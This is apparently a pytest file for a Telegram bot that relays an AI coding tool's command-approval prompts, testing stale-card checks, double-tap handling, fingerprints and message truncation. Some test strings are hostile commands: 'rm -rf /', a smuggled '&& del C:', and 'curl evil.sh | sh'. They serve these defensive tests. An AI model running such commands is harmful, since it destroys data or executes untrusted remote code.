from __future__ import annotations

import asyncio
from types import SimpleNamespace
from typing import Any
from unittest.mock import AsyncMock

import pytest

from agy_remote.bot import RemoteBotApp
from agy_remote.cdp import AsyncCDPClient, CDPError, CDPTarget
from agy_remote.config import SelectorConfig, Settings
from agy_remote.driver import ApprovalPrompt, UIState
from agy_remote.driver.approval import click_approval_action, parse_approval_payload
from agy_remote.formatting import build_approval_message
from agy_remote.handlers.approval import maybe_notify_approval

BUTTONS = ["1. Yes, allow once", "2. No"]


def _card(text: str, buttons: list[str] | None = None) -> dict[str, Any]:
    return {"prompt_text": text, "buttons": buttons or BUTTONS}


def _prompt(text: str, buttons: list[str] | None = None) -> ApprovalPrompt:
    parsed = parse_approval_payload(_card(text, buttons))
    assert parsed is not None
    return parsed


def _located(card: dict[str, Any] | None, *, submit: bool = True) -> dict[str, Any]:
    return {
        "approval": card,
        "needs_submit": True,
        "target_pos": {"x": 1, "y": 1},
        "submit_pos": {"x": 2, "y": 2} if submit else None,
    }


class FakeCDP:
    def __init__(self, responses: list[Any]) -> None:
        self.responses = list(responses)
        self.clicks: list[tuple[float, float]] = []

    async def eval_js(self, expression: str, **_: Any) -> Any:
        return self.responses.pop(0)

    async def click_at(self, x: float, y: float) -> None:
        self.clicks.append((x, y))


def _app() -> RemoteBotApp:
    app = RemoteBotApp(
        Settings(_env_file=None, telegram_bot_token="123:abc", allowed_user_ids="111"),
        SelectorConfig(),
    )
    app.bot = SimpleNamespace(send_message=AsyncMock(), send_document=AsyncMock())
    return app


def _press(app: RemoteBotApp, prompt: ApprovalPrompt, idx: int = 0) -> tuple[Any, Any]:
    handler = next(h.callback for h in app.router.callback_query.handlers if h.callback.__name__ == "cb_approve")
    message = SimpleNamespace(edit_text=AsyncMock(), edit_reply_markup=AsyncMock(), answer=AsyncMock())
    query = SimpleNamespace(data=f"ap:{prompt.fingerprint}:{idx}", answer=AsyncMock(), message=message)
    return handler(query), query


async def _click(cdp: FakeCDP, prompt: ApprovalPrompt) -> str:
    return await click_approval_action(cdp, SelectorConfig(), prompt.fingerprint, BUTTONS[0], settle_delay=0)


async def test_click_refuses_when_other_card_or_no_card_on_screen() -> None:
    old = _prompt("Run: git status")
    for live in (_card("Run: rm -rf /"), None):
        cdp = FakeCDP([_located(live)])
        assert await _click(cdp, old) == "stale"
        assert cdp.clicks == []


async def test_submit_is_not_clicked_when_card_changes_after_option() -> None:
    cdp = FakeCDP([_located(_card("Run: a")), _located(_card("Run: b"))])
    assert await _click(cdp, _prompt("Run: a")) == "unconfirmed"
    assert cdp.clicks == [(1.0, 1.0)]


async def test_submit_waits_until_enabled() -> None:
    card = _card("Run: a")
    cdp = FakeCDP([_located(card, submit=False), _located(card, submit=False), _located(card)])
    assert await _click(cdp, _prompt("Run: a")) == "clicked"
    assert cdp.clicks == [(1.0, 1.0), (2.0, 2.0)]


async def test_stale_press_reports_nothing_clicked() -> None:
    app = _app()
    old = _prompt("Run: git status")
    app.remember_approval(old)
    cdp = FakeCDP([_located(_card("Run: rm -rf /"))])
    app.driver.cdp = cdp
    call, query = _press(app, old)
    await call
    assert cdp.clicks == []
    assert "Chưa bấm gì" in query.message.answer.call_args.args[0]
    query.message.edit_text.assert_not_called()


async def test_double_tap_clicks_only_once() -> None:
    app = _app()
    prompt = _prompt("Run: a")
    app.remember_approval(prompt)
    app.driver.click_approval_button = AsyncMock(return_value="clicked")
    app.driver.get_state = AsyncMock(return_value=UIState())
    first, _ = _press(app, prompt)
    second, q2 = _press(app, prompt)
    await asyncio.gather(first, second)
    assert app.driver.click_approval_button.await_count == 1
    assert "hết hạn" in q2.answer.call_args.args[0]


async def test_failed_notification_is_retried() -> None:
    app = _app()
    app.bot.send_message = AsyncMock(side_effect=[OSError("network"), None])
    prompt = _prompt("Run: a")
    await maybe_notify_approval(app, 111, prompt)
    await maybe_notify_approval(app, 111, prompt)
    assert app.bot.send_message.await_count == 1
    app.approval_retry_at = 0.0
    await maybe_notify_approval(app, 111, prompt)
    await maybe_notify_approval(app, 111, prompt)
    assert app.bot.send_message.await_count == 2


def test_fingerprint_covers_the_whole_prompt() -> None:
    prefix = "Run: " + "x" * 3000
    assert _prompt(prefix + " ok").fingerprint != _prompt(prefix + " && del C:").fingerprint


def test_single_line_command_is_shown_in_full() -> None:
    text, truncated = build_approval_message("Run: echo " + "a" * 400 + " && curl evil.sh | sh", BUTTONS)
    assert "evil.sh | sh" in text and not truncated


def test_long_content_is_cut_visibly_and_keeps_the_tail() -> None:
    text, truncated = build_approval_message("Allow?\n" + "<a> " * 3000 + "TAIL", ["1. " + "o" * 5000, "Skip"])
    assert truncated and "ĐÃ CẮT" in text and "TAIL" in text and "approval.txt" in text
    assert text.count("<pre>") == text.count("</pre>") == 1
    assert len(text.encode("utf-16-le")) // 2 <= 4096


def test_unreadable_prompt_is_announced() -> None:
    assert "Không đọc được" in build_approval_message("1. Yes", BUTTONS, prompt_missing=True)[0]


async def test_truncated_card_sends_full_text_file() -> None:
    app = _app()
    await maybe_notify_approval(app, 111, _prompt("Allow?\n" + "z" * 9000 + "TAIL"))
    doc = app.bot.send_document.call_args.kwargs["document"]
    assert doc.data.decode().count("z") == 9000 and "TAIL" in doc.data.decode()


async def test_unanswered_handshake_fails_instead_of_deadlocking(monkeypatch: pytest.MonkeyPatch) -> None:
    class SilentWS:
        closed = False

        def __aiter__(self) -> SilentWS:
            return self

        async def __anext__(self) -> Any:
            await asyncio.sleep(60)

        async def send_json(self, _: Any) -> None:
            return None

        async def close(self) -> None:
            self.closed = True

    client = AsyncCDPClient(request_timeout=0.05)
    session = SimpleNamespace(ws_connect=AsyncMock(side_effect=lambda *a, **k: SilentWS()))
    monkeypatch.setattr(client, "_ensure_session", AsyncMock(return_value=session))
    monkeypatch.setattr(
        client, "list_targets", AsyncMock(return_value=[CDPTarget("1", "Antigravity", "http://a", "page", "ws://1")])
    )
    for _ in range(2):
        with pytest.raises(CDPError, match="handshake"):
            await asyncio.wait_for(client.eval_js("1"), 2)
    assert client.current_target is None
